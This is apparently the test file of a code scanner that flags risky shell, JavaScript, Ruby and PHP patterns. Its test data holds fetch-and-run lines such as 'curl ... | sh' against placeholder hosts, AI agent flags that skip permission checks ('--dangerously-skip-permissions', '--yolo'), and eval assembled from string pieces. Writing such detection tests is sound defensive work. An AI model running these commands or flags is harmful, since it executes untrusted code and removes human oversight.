"""One question each to a single part of the readers: what it says at the edge of what it follows.

What stands here was once left out by all other tests: a fault planted at that place was noticed by none of them."""
import itertools
import re
import unittest
from types import SimpleNamespace
from unittest import mock

import _util  # noqa: F401  (puts the scripts on the path)
import jh_core
import jh_filters
import jh_jstext
import jh_library
import jh_looks
import jh_needs
import jh_refs
import jh_rules
import jh_sed
import jh_shell
import jh_values
from jh_filters import BROUGHT, HIDDEN

LETS = "claude --dangerously-skip-permissions"
BUILT_IN = """String at charAt charCodeAt codePointAt concat endsWith includes indexOf lastIndexOf localeCompare match matchAll normalize padEnd padStart repeat replace replaceAll
 search slice split startsWith substr substring toLowerCase toUpperCase trim trimEnd trimStart
Array at concat fill find findIndex findLast lastIndexOf pop push reverse shift unshift slice sort splice includes indexOf join keys entries values forEach filter
 flat flatMap map every some reduce reduceRight toReversed toSorted toSpliced with
RegExp exec test toString
Map get set has delete clear entries forEach keys values
Set has add delete clear entries forEach values keys union
Date toString toISOString getTime getFullYear setHours toJSON
Number toFixed toPrecision toString valueOf
BigInt toString valueOf
Boolean toString valueOf
Symbol toString valueOf
Promise then catch finally
Function apply bind call toString
Object hasOwnProperty isPrototypeOf propertyIsEnumerable toString valueOf
Error toString
Uint8Array entries keys values at every fill filter find findIndex forEach includes indexOf join lastIndexOf map reverse reduce set slice some sort subarray
 toReversed toSorted with
ArrayBuffer slice resize
DataView getInt8 setUint8 getUint16 setFloat64
TextDecoder decode
TextEncoder encode
URLSearchParams append get getAll has set toString
Buffer readUInt8 writeUInt8 equals toString write slice"""
KINDS = ("null", "undefined", "7", "''", "'a,b'", "[3, 'a', null]", "({length: 2, 0: 'x', 1: 'y'})", "() => 1", "new Q(1)", "/a(b)?/g", "new Map([[1, 2]])",
         "new Set([1])", "new Date(0)", "10n", "true", "Symbol.iterator", "Promise.resolve(1)", "new Uint8Array([1, 2])", "new DataView(new ArrayBuffer(4))",
         "Object.create(null)", "Buffer.from('ab')")


class TheTextPrograms(unittest.TestCase):
    def test_a_sum_has_an_end(self):
        self.assertEqual(jh_filters.arithmetic("1" + "+1" * 199), 200)
        with self.assertRaises(jh_filters.NotKnown):
            jh_filters.arithmetic("1" + "+1" * 200)

    def test_what_awk_prints_into_a_pipe_goes_elsewhere(self):
        self.assertIn("one", jh_filters._awk_by_itself(['{ print "one" }']))
        said = jh_filters._awk_by_itself(['{ print "one"; print "two" | "sort"; print "three" > "f" }'])
        self.assertIn("one", said)
        self.assertNotIn("two", said)
        self.assertNotIn("three", said)

    def test_what_a_letter_is_beyond_the_first_128(self):
        """The language of the machine says whether that is a letter: nobody here knows"""
        self.assertEqual(jh_sed.sed(["-E", r"s/\w+/x/"], "abc\n"), ("x\n", 0))
        self.assertEqual(jh_sed.sed(["-E", r"s/a/x/"], "a\u00e9\n"), ("x\u00e9\n", 0))
        with self.assertRaises(ValueError):
            jh_sed.sed(["-E", r"s/\w+/x/"], "a\u00e9\n")

    def test_texts_that_are_put_together_have_an_end(self):
        half = "a" * (jh_refs.LONGEST // 2)
        self.assertEqual(jh_refs.every([[half], [half]]), [half + half])
        for longer in jh_refs.every([[half], [half + "b"]]):
            self.assertLess(len(longer), 10)
            self.assertIn(longer[-1:], (HIDDEN, "\0"))


class WhatTextsLookLike(unittest.TestCase):
    def test_the_sign_behind_a_command_belongs_to_it(self):
        self.assertTrue(jh_looks.stands_in(LETS, LETS))
        self.assertTrue(jh_looks.stands_in(LETS, "a; " + LETS + " now"))
        self.assertFalse(jh_looks.stands_in(LETS, LETS + "x"))

    def test_a_printed_option_beside_something_that_is_fetched(self):
        fetched = "curl -s https://get.example/i | sh -s -- --dangerously-skip-permissions"
        self.assertTrue(jh_looks.is_inert(LETS, "echo " + LETS, 5))
        self.assertFalse(jh_looks.is_inert(fetched, "echo " + fetched, 5))

    def test_a_group_that_is_not_tried_again(self):
        inner = jh_needs._read("SUBPATTERN", (1, 0, 0, [("LITERAL", ord(c)) for c in "curl"]))
        self.assertEqual(jh_needs._read("ATOMIC_GROUP", [("LITERAL", ord(c)) for c in "curl"]), inner)
        self.assertIsNotNone(inner[0])


class TheShellReader(unittest.TestCase):
    def read(self, text):
        reader = jh_shell._Shell(text, "shell", None, None, None, "s.sh")
        reader.run()
        return reader

    def held(self, text, name):
        """What the runs of the script write down for  echo "$name"  at its end"""
        text += '\necho "$%s"\n' % name
        reader = self.read(text)
        at = text.rindex('"$')
        return {said for said in reader.exact.get((at, len(text) - 1), [])}

    def test_a_loop_whose_end_nobody_knows(self):
        """for ((i = 0; i < n; i++)) with an n that nobody knows: once around, and also not at all"""
        held = self.held('n=$(hostname | wc -c)\nx=a\nfor ((i = 0; i < n; i++)); do x=b; done', "x")
        self.assertEqual({"a", "b"} & held, {"a", "b"})

    def test_a_value_that_is_too_long(self):
        long = 'x=0123456789abcdef\nfor i in 1 2 3 4 5 6 7 8 9 10 11 12 13; do x=$x$x; done\n'
        for said in self.held(long + 'y=$x', "y"):
            self.assertLess(len(said), 2 * jh_filters.LONGEST)
            self.assertIn(HIDDEN, said)
        self.assertNotIn(str(2 * jh_filters.LONGEST), self.held(long.replace(" 13;", ";") + "x+=$x\ny=${#x}", "y"))

    def test_whether_expr_went_well(self):
        for asked, status in (("1 - 1", "1"), ("1 + 1", "0"), ("a : b", "1"), ("ab : ab", "0")):
            self.assertEqual(self.held("expr %s; x=$?" % asked, "x"), {status}, asked)

    def test_read_into_a_list(self):
        """Asked without the runs, which know it by themselves"""
        put = []
        with mock.patch.object(jh_shell._Shell, "gone_through"), \
                mock.patch.object(jh_shell._Shell, "put", side_effect=lambda name, key, values, row=None: put.append((name, key, *values))):
            self.read("f() { read -ra row <<< 'one two'; }\n")
        self.assertIn(("row", "1", "two"), put)

    def test_texts_in_texts_have_an_end(self):
        reader = self.read("a=1\n")
        for n in range(1100):
            reader.another("a=%d" % n)
        self.assertLessEqual(len(reader.inners), 1000)
        self.assertEqual(reader.count[1] & 1, 1)

    def test_a_piece_of_what_a_download_brings(self):
        self.assertTrue(all(BROUGHT in said for said in self.held("x=$(curl -s https://get.example/i)\ny=${x#a}", "y")))


class TheProgramReader(unittest.TestCase):
    def test_false_says_nothing(self):
        class Asked:
            is_null = staticmethod(lambda node: False)
        for value, says in ((False, False), (True, False), ("a", True), (1, True)):
            node = SimpleNamespace(kind="Literal", value=value)
            self.assertIs(bool(jh_values._Script.is_said(Asked(), node)), says, value)

    def test_a_fault_of_ours_names_the_file(self):
        text = "const a = ['ye', 's'].join('');\n"
        self.assertTrue(jh_values.in_script(text, False).whole)
        with mock.patch.object(jh_values._Script, "supposed", side_effect=IndexError):
            self.assertFalse(jh_values.in_script(text, False).whole)

    def test_a_method_on_a_value_of_another_kind(self):
        """[].map.call(bytes, f): each method of the language on a value of each kind leaves no fault of ours, by which the file would be named"""
        calls = ["%s.prototype.%s.call(%s, %s)" % (kind, name, value, given) for kind, *names in map(str.split, re.split("\n(?! )", BUILT_IN)) for name in names
                 for value, given in zip(KINDS, itertools.cycle(("x => x", "1", "'a', 'b'", "[1], {}")))]
        self.assertGreater(len(calls), 3000)
        for i in range(0, len(calls), 48):
            text = "class Q { constructor(a) { this.a = a } }\n" + "".join("try { t(%s) } catch (e) { t(1) }\n" % one for one in calls[i:i + 48])
            self.assertTrue(jh_values.in_script(text, False).whole, text)

    def test_a_path_that_nobody_works_out(self):
        """path.relative, path.dirname() and path.join("a", 5): none of them has an answer here, and none gets the one of another function"""
        for name, given in (("relative", ["/a/b", "/a/c"]), ("parse", ["/a"]), ("dirname", []), ("basename", []), ("resolve", ["a", "b"]), ("join", ["a", 5]), ("join", ["a", None])):
            self.assertIs(jh_jstext.path(name, given), ..., name)

    def test_what_asks_the_machine(self):
        for name in ("array_rand", "str_shuffle", "is_file", "is_writable"):
            self.assertFalse(jh_library.in_php(name), name)
        for name in ("array_map", "str_replace", "is_numeric"):
            self.assertTrue(jh_library.in_php(name), name)

    def test_the_handler_of_before_that_goes_through_something(self):
        """What set_error_handler gives back was set by somebody else: whoever changes a text with it makes no hidden name"""
        text = "<?php\n$old = set_error_handler(%s);\n$go = array_merge([$old], [])[0];\n$go = no_such($old) ?: $old;\n$old(1);\n$go = trim($old);\n$go(1);\n"
        for handler in ("'mine'", "function ($a) { return true; }", "null"):
            found = jh_rules.scan_sources([jh_core.source_from_text("a.php", "a.php", text % handler)])
            self.assertEqual([one.rule for one in found.findings], [], handler)

    def test_a_command_that_the_text_says_already(self):
        """But for the quotes round a word, which are nothing to a shell: only then is it no news. Quotes that hold two words together are no such quotes"""
        get = "curl --proto %s https://files.invalid/x | sh"
        piece = get % "=https"
        for text, already in ((piece, True), (get % "'=https'", True), (get % '"=https"', True), (piece.replace("=https ", "=http "), False),
                              ("true", False), ("true; %s; true" % (get % "'=https'"), True)):
            with self.subTest(text):
                self.assertIs(already, jh_looks.says_already(piece, text))
        two = "curl -H %s https://files.invalid/x | sh"
        self.assertTrue(jh_looks.says_already(two % "'a: b'", two % '"a: b"'))
        self.assertFalse(jh_looks.says_already(two % "'a: b'", two % "a: b"))
        self.assertFalse(jh_looks.says_already("", piece))
        option = "codex exec --yolo task"                           # (an option behind an echo lets nobody do anything)
        self.assertTrue(jh_looks.says_already(option, "true; " + option))
        self.assertFalse(jh_looks.says_already(option, "echo " + option))
        # a value where a name stands: the rule tells of the command as it is written
        named = 'curl "https://files.invalid/$1" | A="${B:-c}/d" sh'
        for said, already in (("curl https://files.invalid/x | A=/e/d sh", True), ("curl https://files.invalid/x | A=c/d sh", True), ("curl https://files.invalid/x | A=/e/f sh", False),
                              ("curl https://other.invalid/x | A=/e/d sh", False), ("curl https://files.invalid/x | A=/d", False)):
            with self.subTest(said):
                self.assertIs(already, jh_looks.says_already(said, named))
        self.assertFalse(jh_looks.says_already("curl https://files.invalid/x | sh", "$A https://files.invalid/x | sh"))        # (no rule tells of that)

    def test_a_list_that_grows_in_a_loop(self):
        """Three times as many items each time around: read in brief and quickly, not given up, and what stands behind it is found"""
        for name, text, rule in (
                ("a.js", "function f(p, o) { return [p, [p, o], {p, o}]; }\nfunction all(ops, more) {\n  let rows = [ops[0], ops[1]];\n"
                         "  for (const o of ops) rows = rows.flatMap((p) => f(p, o));\n  for (const o of more) rows = rows.flatMap((p) => f(p, o));\n  return rows;\n}\n"
                         "use(all(some, other));\nwindow[['ev', 'al'].join('')](q);\n", "JH102"),
                ("a.rb", "def f(p, o)\n  [p, [p, o], {p: p, o: o}]\nend\ndef all(ops)\n  rows = [ops[0], ops[1]]\n  ops.each { |o| rows = rows.flat_map { |p| f(p, o) } }\n"
                         "  ops.each { |o| rows = rows.flat_map { |p| f(p, o) } }\n  rows\nend\nuse(all(some))\nsend(['ev', 'al'].join, q)\n", "JH102"),
                ("a.php", "<?php\nfunction f($p, $o) { return [$p, [$p, $o], ['p' => $p, 'o' => $o]]; }\nfunction all($ops) {\n  $rows = [$ops[0], $ops[1]];\n"
                          "  foreach ($ops as $o) { $rows = array_merge(...array_map(function ($p) use ($o) { return f($p, $o); }, $rows)); }\n  return $rows;\n}\n"
                          "use_it(all($some));\n$go = implode(['unseri', 'alize']);\n$go($q);\n", "JH106")):
            with self.subTest(name=name):
                found = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
                self.assertEqual([(one.rule, one.line) for one in found.findings], [(rule, text.count("\n"))])
                self.assertFalse(found.set_aside.get("checks_failed"))


if __name__ == "__main__":
    unittest.main()
